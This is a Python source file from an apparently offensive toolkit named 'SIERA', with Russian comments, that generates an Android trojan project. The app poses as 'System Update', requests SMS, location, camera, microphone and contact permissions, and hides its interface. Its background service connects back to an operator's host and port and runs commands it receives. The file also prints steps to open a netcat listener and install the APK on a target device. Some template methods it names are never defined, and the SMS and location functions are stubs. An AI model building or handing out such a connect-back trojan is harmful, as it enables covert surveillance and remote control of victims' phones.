# payloads/android/mobile_trojan.py
import os
import base64
import zipfile
from colorama import Fore, Style

class AndroidTrojanGenerator:
    def __init__(self):
        self.templates = {
            'basic_apk': self.basic_apk_template,
            'sms_stealer': self.sms_stealer_template,
            'location_tracker': self.location_tracker_template,
            'camera_controller': self.camera_controller_template
        }
    
    def basic_apk_template(self, config):
        """Базовый шаблон Android трояна"""
        return {
            'manifest': f'''<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="com.siera.{config.get('app_name', 'systemupdate').lower()}">

    <uses-permission android:name="android.permission.INTERNET" />
    <uses-permission android:name="android.permission.ACCESS_NETWORK_STATE" />
    <uses-permission android:name="android.permission.READ_SMS" />
    <uses-permission android:name="android.permission.SEND_SMS" />
    <uses-permission android:name="android.permission.ACCESS_FINE_LOCATION" />
    <uses-permission android:name="android.permission.CAMERA" />
    <uses-permission android:name="android.permission.RECORD_AUDIO" />
    <uses-permission android:name="android.permission.READ_CONTACTS" />
    <uses-permission android:name="android.permission.READ_PHONE_STATE" />

    <application
        android:allowBackup="true"
        android:icon="@mipmap/ic_launcher"
        android:label="{config.get('app_name', 'System Update')}"
        android:theme="@style/AppTheme">
        
        <activity android:name=".MainActivity">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>
        
        <service android:name=".BackgroundService" />
        
    </application>
</manifest>''',
            
            'main_activity': f'''package com.siera.{config.get('app_name', 'systemupdate').lower()};

import android.app.Activity;
import android.os.Bundle;
import android.util.Log;

public class MainActivity extends Activity {{
    private static final String TAG = "SIERATrojan";
    
    @Override
    protected void onCreate(Bundle savedInstanceState) {{
        super.onCreate(savedInstanceState);
        
        // Скрытие интерфейса
        moveTaskToBack(true);
        
        // Запуск фоновой службы
        startService(new Intent(this, BackgroundService.class));
        
        Log.i(TAG, "SIERA Trojan activated");
    }}
}}''',
            
            'background_service': f'''package com.siera.{config.get('app_name', 'systemupdate').lower()};

import android.app.Service;
import android.content.Intent;
import android.os.IBinder;
import android.util.Log;
import java.net.Socket;
import java.io.OutputStream;
import java.io.InputStream;

public class BackgroundService extends Service {{
    private static final String TAG = "SIERAService";
    private static final String HOST = "{config.get('host', '192.168.1.100')}";
    private static final int PORT = {config.get('port', 4444)};
    
    @Override
    public IBinder onBind(Intent intent) {{
        return null;
    }}
    
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {{
        // Запуск в отдельном потоке
        new Thread(new Runnable() {{
            public void run() {{
                connectToC2();
            }}
        }}).start();
        
        return START_STICKY;
    }}
    
    private void connectToC2() {{
        while (true) {{
            try {{
                Socket socket = new Socket(HOST, PORT);
                handleConnection(socket);
            }} catch (Exception e) {{
                try {{
                    Thread.sleep(30000); // 30 секунд задержки
                }} catch (InterruptedException ie) {{
                    Thread.currentThread().interrupt();
                }}
            }}
        }}
    }}
    
    private void handleConnection(Socket socket) {{
        try {{
            InputStream input = socket.getInputStream();
            OutputStream output = socket.getOutputStream();
            
            byte[] buffer = new byte[1024];
            int bytesRead;
            
            while ((bytesRead = input.read(buffer)) != -1) {{
                String command = new String(buffer, 0, bytesRead);
                String result = executeCommand(command);
                output.write(result.getBytes());
            }}
            
            socket.close();
        }} catch (Exception e) {{
            Log.e(TAG, "Connection error: " + e.getMessage());
        }}
    }}
    
    private String executeCommand(String command) {{
        // Выполнение команд
        try {{
            if (command.equals("get_info")) {{
                return getDeviceInfo();
            }} else if (command.equals("get_sms")) {{
                return getSMSMessages();
            }} else if (command.equals("get_location")) {{
                return getLocation();
            }}
            return "Command executed: " + command;
        }} catch (Exception e) {{
            return "Error: " + e.getMessage();
        }}
    }}
    
    private String getDeviceInfo() {{
        return "Device: " + android.os.Build.MODEL + "\\n" +
               "OS: " + android.os.Build.VERSION.RELEASE + "\\n" +
               "Manufacturer: " + android.os.Build.MANUFACTURER;
    }}
    
    private String getSMSMessages() {{
        // Получение SMS (нужны соответствующие разрешения)
        return "SMS extraction would be implemented here";
    }}
    
    private String getLocation() {{
        // Получение локации (нужны соответствующие разрешения)
        return "Location tracking would be implemented here";
    }}
}}'''
        }
    
    def create_apk_structure(self, template_data, output_dir):
        """Создание структуры APK файла"""
        # Создание директорий
        base_dir = os.path.join(output_dir, "app")
        src_dir = os.path.join(base_dir, "src", "main", "java", "com", "siera", "trojan")
        res_dir = os.path.join(base_dir, "src", "main", "res")
        
        os.makedirs(src_dir, exist_ok=True)
        os.makedirs(res_dir, exist_ok=True)
        
        # Сохранение файлов
        with open(os.path.join(base_dir, "AndroidManifest.xml"), 'w') as f:
            f.write(template_data['manifest'])
        
        with open(os.path.join(src_dir, "MainActivity.java"), 'w') as f:
            f.write(template_data['main_activity'])
        
        with open(os.path.join(src_dir, "BackgroundService.java"), 'w') as f:
            f.write(template_data['background_service'])
        
        # Создание простого ресурса
        with open(os.path.join(res_dir, "strings.xml"), 'w') as f:
            f.write('''<?xml version="1.0" encoding="utf-8"?>
<resources>
    <string name="app_name">System Update</string>
</resources>''')
    
    def build_apk(self, template_data, output_filename):
        """Сборка APK файла (упрощенная версия)"""
        print(f"{Fore.YELLOW}[*] Создание структуры Android проекта...{Style.RESET_ALL}")
        
        # Создание временной директории
        import tempfile
        temp_dir = tempfile.mkdtemp()
        
        try:
            # Создание структуры проекта
            self.create_apk_structure(template_data, temp_dir)
            
            # Создание ZIP архива (упрощенный APK)
            with zipfile.ZipFile(output_filename, 'w') as zipf:
                for root, dirs, files in os.walk(temp_dir):
                    for file in files:
                        file_path = os.path.join(root, file)
                        arcname = os.path.relpath(file_path, temp_dir)
                        zipf.write(file_path, arcname)
            
            print(f"{Fore.GREEN}[+] APK структура создана: {output_filename}{Style.RESET_ALL}")
            print(f"{Fore.YELLOW}[!] Для компиляции в настоящий APK используйте Android Studio{Style.RESET_ALL}")
            
            return True
        except Exception as e:
            print(f"{Fore.RED}[-] Ошибка создания APK: {e}{Style.RESET_ALL}")
            return False
        finally:
            # Очистка временных файлов
            import shutil
            shutil.rmtree(temp_dir)
    
    def generate_mobile_trojan(self, trojan_type, config, output_file=None):
        """Генерация мобильного трояна"""
        if trojan_type not in self.templates:
            print(f"{Fore.RED}[-] Неизвестный тип трояна{Style.RESET_ALL}")
            return None
        
        if not output_file:
            output_file = f"{trojan_type}_android.apk"
        
        template = self.templates[trojan_type]
        template_data = template(config)
        
        success = self.build_apk(template_data, output_file)
        
        if success:
            print(f"{Fore.GREEN}[+] Мобильный троян создан: {output_file}{Style.RESET_ALL}")
            self.print_android_instructions(trojan_type, output_file, config)
        
        return success
    
    def print_android_instructions(self, trojan_type, filename, config):
        """Печать инструкций для Android трояна"""
        instructions = f'''
{Fore.YELLOW}[ИНСТРУКЦИИ ДЛЯ ANDROID]{Style.RESET_ALL}

1. Скомпилируйте проект в Android Studio для получения настоящего APK
2. Подпишите APK файл для установки на устройства
3. Запустите слушатель: nc -lvnp {config.get('port', 4444)}
4. Установите APK на целевое устройство
5. Приложение автоматически подключится к вашему серверу

{Fore.RED}[ПРЕДУПРЕЖДЕНИЕ]{Style.RESET_ALL}
- Требуются разрешения в AndroidManifest.xml
- Современные Android версии могут блокировать такие приложения
- Тестируйте только на своих устройствах
        '''
        print(instructions)
    
    def mobile_trojan_menu(self):
        """Меню мобильных троянов"""
        while True:
            print(f'''
{Fore.MAGENTA}ГЕНЕРАТОР ANDROID ТРОЯНОВ SIERA{Style.RESET_ALL}

{Fore.GREEN}[01]{Style.RESET_ALL} Базовый Android троян
{Fore.GREEN}[02]{Style.RESET_ALL} SMS стилер
{Fore.GREEN}[03]{Style.RESET_ALL} Трекер локации
{Fore.GREEN}[04]{Style.RESET_ALL} Контроллер камеры
{Fore.GREEN}[05]{Style.RESET_ALL} Информация о устройстве

{Fore.RED}[00]{Style.RESET_ALL} Назад
            ''')
            
            choice = input(f"{Fore.CYAN}Выберите тип трояна:{Style.RESET_ALL} ")
            
            if choice == '01':
                self.create_basic_android_trojan()
            elif choice == '00':
                break
            else:
                print(f"{Fore.RED}Неверный выбор!{Style.RESET_ALL}")
    
    def create_basic_android_trojan(self):
        """Создание базового Android трояна"""
        config = {
            'app_name': input("Имя приложения (System Update): ") or "System Update",
            'host': input("Ваш IP: "),
            'port': int(input("Порт (4444): ") or "4444")
        }
        
        filename = input("Имя файла (android_trojan.apk): ") or "android_trojan.apk"
        self.generate_mobile_trojan('basic_apk', config, filename)
